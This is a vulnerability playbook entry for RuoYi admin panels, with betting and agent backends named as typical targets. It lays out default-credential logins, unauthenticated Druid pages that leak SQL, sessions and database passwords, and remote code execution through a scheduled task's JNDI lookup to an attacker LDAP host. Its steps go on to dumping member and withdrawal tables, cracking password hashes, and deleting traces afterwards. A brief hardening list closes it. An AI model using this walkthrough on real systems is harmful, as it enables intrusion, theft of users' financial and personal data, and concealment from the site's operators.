---
title: RuoYi Admin Default Credentials / Druid / Scheduled Task RCE
cve: None (deployment + implementation flaws)
severity: critical
cvss: 9.0
product: RuoYi (and forked betting/agent backends)
versions: 4.x / 3.x / forked variants
ports: 80, 443, 8080, 9090
keywords: ruoyi, RuoYi, druid, admin123, quartz, scheduled task, prod-api
verified: false
sources: Compiled from public material (business logic / implementation / configuration flaws, no CVE; see references at end)
---

## Fingerprinting

```
Frontend: login page title/RuoYi copyright, "若依管理系统" (RuoYi Management System), /prod-api/ prefix in /index
Paths: /prod-api/  /dev-api/  /prod-api/system/user/list  /druid/index.html
      /swagger-ui.html  /v2/api-docs  /prod-api/v2/api-docs
Default: admin/admin123
```

Forked sites often change the title, but paths like `/prod-api/`, `/druid/`, `/tool/gen` are habitually left unchanged.

## Prerequisites

- Admin panel or API reachable from the internet (common on betting sites: `admin.xxx.com`, `agent.xxx.com`).

## PoC

```http
### 1) Default credentials
POST /prod-api/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":"admin123","code":"","uuid":""}

### 2) Druid monitoring unauthenticated (obtain SQL, URIs, sessions)
GET /druid/index.html HTTP/1.1
GET /druid/sql.html HTTP/1.1
GET /druid/websession.html HTTP/1.1

### 3) Unauthenticated endpoints (some versions don't block /prod-api)
GET /prod-api/system/user/list?pageNum=1&pageSize=10 HTTP/1.1
```

## Exploitation Steps

1. After fingerprint confirmation, try default credentials plus `admin/123456`, `admin/admin888`; these sites reskin but don't change accounts.
2. The Druid pages expose `系统登录账号` (system login accounts), slow SQL, URI statistics → directly locate unauthenticated endpoints and the datasource (`spring.datasource.url/username/password` is often in `druid/datasource.html`).
3. Once inside the admin panel → `系统监控 → 定时任务` (System Monitoring → Scheduled Tasks): change `invokeTarget` to
   `javax.naming.InitialContext.lookup('ldap://attacker/a')` (older JDK) or a `com.ruoyi...` reflection chain, set `cron` to 1 minute, triggering RCE on execution.
4. Alternative: `代码生成 → 导入表 → 生成代码` (Code Generation → Import Table → Generate Code) can write files into the template directory (restricted in some versions), or find unauthenticated write endpoints under `工具 → swagger` (Tools → swagger).
5. With DB access, dump member/order/agent/withdrawal-review tables; grab `password` (bcrypt) from `sys_user` for offline cracking.
6. Cleanup: delete the scheduled task, delete generated menu/table records, delete uploaded files.

## Fixes and Mitigations (Hardening)

- Change default credentials and enforce complexity; remove sample accounts and demo menus.
- Add authentication to the `druid` monitoring pages or take them offline entirely (`spring.datasource.druid.stat-view-servlet.enabled=false`).
- Restrict `/prod-api` to internal/management networks; disable swagger; disable `tool/gen` in production.
- Whitelist scheduled task `invokeTarget` values (only allow registered bean methods) and alert on `cron` changes.

## References

- RuoYi official security advisories and issues; Druid StatViewServlet documentation.
